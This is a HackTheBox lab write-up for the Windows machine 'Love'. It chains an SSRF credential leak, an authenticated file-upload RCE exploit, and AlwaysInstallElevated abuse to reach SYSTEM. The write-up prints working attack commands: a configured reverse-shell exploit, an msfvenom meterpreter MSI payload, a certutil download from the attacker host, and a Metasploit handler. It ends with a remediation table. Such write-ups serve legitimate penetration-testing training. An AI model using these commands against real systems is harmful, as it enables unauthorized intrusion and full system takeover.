# Love — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.48.103 | **Attacker IP:** 10.10.15.130

## Machine info

![Machine card](images/01-machine-card.png)

## Summary

**Love** is a HackTheBox machine built around a server-side request forgery vulnerability in a staging file-scanning utility that discloses administrative credentials for a separate voting application, enabling exploitation of an authenticated file upload vulnerability that leads to remote code execution and an escalation to SYSTEM through an insecure Windows installer policy.

**Attack chain:** SSRF via Free File Scanner → Voting System Credential Disclosure → Voting System Authenticated Remote Code Execution → AlwaysInstallElevated Abuse via Malicious MSI → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.48.103

PORT     STATE SERVICE      VERSION
80/tcp   open  http         Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1j PHP/7.3.27)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-server-header: Apache/2.4.46 (Win64) OpenSSL/1.1.1j PHP/7.3.27
|_http-title: Voting System using PHP
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
443/tcp  open  ssl/http     Apache httpd 2.4.46 (OpenSSL/1.1.1j PHP/7.3.27)
|_http-title: 403 Forbidden
| ssl-cert: Subject: commonName=staging.love.htb/organizationName=ValentineCorp/stateOrProvinceName=m/countryName=in
| Not valid before: 2021-01-18T14:00:16
|_Not valid after:  2022-01-18T14:00:16
| tls-alpn: 
|_  http/1.1
|_ssl-date: TLS randomness does not represent time
|_http-server-header: Apache/2.4.46 (Win64) OpenSSL/1.1.1j PHP/7.3.27
445/tcp  open  microsoft-ds Windows 10 Pro 19042 microsoft-ds (workgroup: WORKGROUP)
3306/tcp open  mysql        MariaDB 10.3.24 or later (unauthorized)
5000/tcp open  http         Apache httpd 2.4.46 (OpenSSL/1.1.1j PHP/7.3.27)
|_http-server-header: Apache/2.4.46 (Win64) OpenSSL/1.1.1j PHP/7.3.27
|_http-title: 403 Forbidden
Service Info: Hosts: www.example.com, LOVE, www.love.htb; OS: Windows; CPE: cpe:/o:microsoft:windows
Host script results:
|_clock-skew: mean: 3h01m34s, deviation: 4h37m09s, median: 21m33s
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery: 
|   OS: Windows 10 Pro 19042 (Windows 10 Pro 6.3)
|   OS CPE: cpe:/o:microsoft:windows_10::-
|   Computer name: Love
|   NetBIOS computer name: LOVE\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-12-28T02:16:29-08:00
| smb2-time: 
|   date: 2026-12-28T10:16:31
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
```

The scan revealed a `Voting System` application on port 80 and the `staging.love.htb` hostname through the TLS certificate on port 443, prompting further web enumeration of both hosts.

The discovered hostname was added to the local resolver.

```
sudo nano /etc/hosts
10.129.48.103   staging.love.htb
```

## 2. Web Enumeration and SSRF via the Free File Scanner

Port 80 hosted a standard `Voting System` login page with no immediately exploitable vulnerability:

![Voting System login page](images/02-voting-system-login.png)

The `staging.love.htb` virtual host instead exposed a `Free File Scanner` application branded as `ValentineCorp`:

![Free File Scanner homepage](images/03-free-file-scanner.png)

The application accepted a URL to scan for malware signatures:

![Free File Scanner form](images/04-file-scanner-form.png)

Submitting `127.0.0.1:5000`, the same port that returned `403 Forbidden` externally, served a password dashboard disclosing credentials for the `Voting System` administration panel:

![SSRF password dashboard](images/05-password-dashboard.png)

The `Free File Scanner` was vulnerable to server-side request forgery, allowing the internally-restricted service on port 5000 to be reached through the staging application.

## 3. Remote Code Execution via Voting System

A search for public exploits targeting the application returned several candidates.

```
searchsploit Voting System 1.0
---------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                    |  Path
---------------------------------------------------------------------------------- ---------------------------------
Online Voting System 1.0 - Authenticated Remote Code Execution (RCE)              | php/webapps/50076.txt
Online Voting System 1.0 - Authentication Bypass (SQLi)                           | php/webapps/50075.txt
Online Voting System 1.0 - SQL Injection (SQLi) (Authentication Bypass) + Remote  | php/webapps/50088.py
Voting System 1.0 - Authenticated File Upload Remote Code Execution (RCE)         | php/webapps/49445.py
Voting System 1.0 - Authentication Bypass (SQLI)                                  | php/webapps/49843.txt
Voting System 1.0 - Unauthenticated Remote Code Execution (RCE)                   | php/webapps/49846.txt
Voting System 1.0 - Unauthenticated Time-Based SQL Injection (SQLi)               | php/webapps/49817.txt
---------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

The authenticated file upload exploit matching the disclosed credentials was mirrored locally.

```
searchsploit -m php/webapps/49445.py
```

The script's configurable header was set with the target's address, the leaked credentials and the attacker's listener details.

```
IP = "10.129.48.103" # Website's URL
USERNAME = "admin" #Auth username
PASSWORD = "@LoveIsInTheAir!!!!" # Auth Password
REV_IP = "10.10.15.130" # Reverse shell IP
REV_PORT = "4444" # Reverse port
```

The script's hardcoded endpoints assumed the application was deployed under a `/votesystem/` directory, which did not match the target. The endpoint variables were adjusted to the web root.

```
INDEX_PAGE = f"http://{IP}/admin/index.php"
LOGIN_URL = f"http://{IP}/admin/login.php"
VOTE_URL = f"http://{IP}/admin/voters_add.php"
CALL_SHELL = f"http://{IP}/images/shell.php"
```

With the corrected endpoints, the exploit authenticated and delivered its payload successfully:

![Exploit execution](images/06-exploit-success.png)

A listener caught the resulting callback as a reverse shell:

![Reverse shell](images/07-reverse-shell.png)

The target file was present directly on `Phoebe`'s desktop:

![User target file](images/08-user-flag.png)

## 4. Privilege Escalation via AlwaysInstallElevated

A `winPEASx64.exe` scan showed the `AlwaysInstallElevated` policy enabled for both the local machine and the current user, a condition abusable by installing a malicious MSI file to obtain SYSTEM privileges.

```
HKLM policy value: 1
HKCU policy value: 1
Both AlwaysInstallElevated policy values are 1: review elevated MSI installation for this user (value types and effective policy are unverified).
```

A malicious MSI file was generated.

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.15.130 LPORT=5555 -f msi -o virus.msi
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 509 bytes
Final size of msi file: 159744 bytes
Saved as: virus.msi
```

The file was served from the attacker machine.

```
python3 -m http.server
```

It was then downloaded to the target using `certutil`:

```
C:\Users\Phoebe\Desktop>certutil -split -urlcache -f http://10.10.15.130:8000/virus.msi
CertUtil: -URLCache command completed successfully.
```

A handler was configured to catch the resulting session.

```
msf > use multi/handler
msf exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
msf exploit(multi/handler) > set lhost 10.10.15.130
msf exploit(multi/handler) > set lport 5555
```

The installer was executed on the target with elevated privileges, triggering the `Meterpreter` callback.

```
C:\Users\Phoebe\Desktop>virus.msi
```

The handler caught the callback and the `Meterpreter` session opened successfully:

![Meterpreter session opened via AlwaysInstallElevated](images/09-meterpreter-session.png)

SYSTEM privileges were confirmed directly:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

A native shell was spawned from the session:

```
meterpreter > shell
Process 1528 created.
Channel 1 created.
Microsoft Windows [Version 10.0.19042.867]
(c) 2020 Microsoft Corporation. All rights reserved.

C:\WINDOWS\system32>
```

The target file was present directly on `Administrator`'s desktop:

![Root target file](images/10-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| The `Free File Scanner` on `staging.love.htb` accepted an arbitrary URL and fetched it server-side, allowing requests to internally-restricted services | Validate scan targets against an allowlist and block requests to loopback and internal address ranges |
| The internal dashboard on port 5000 stored the `Voting System` administrator password in plain text, reachable once the SSRF primitive was available | Avoid exposing credential material through internal-only services and store secrets in a managed vault instead |
| `Voting System 1.0` allowed an authenticated user to upload and execute arbitrary PHP through its file upload feature | Upgrade to a patched version or restrict upload functionality to validated file types enforced server-side |
| The `AlwaysInstallElevated` policy was enabled for both the local machine and the current user, letting any user install an MSI file as `SYSTEM` | Disable `AlwaysInstallElevated` in Group Policy for both the computer and user configuration |
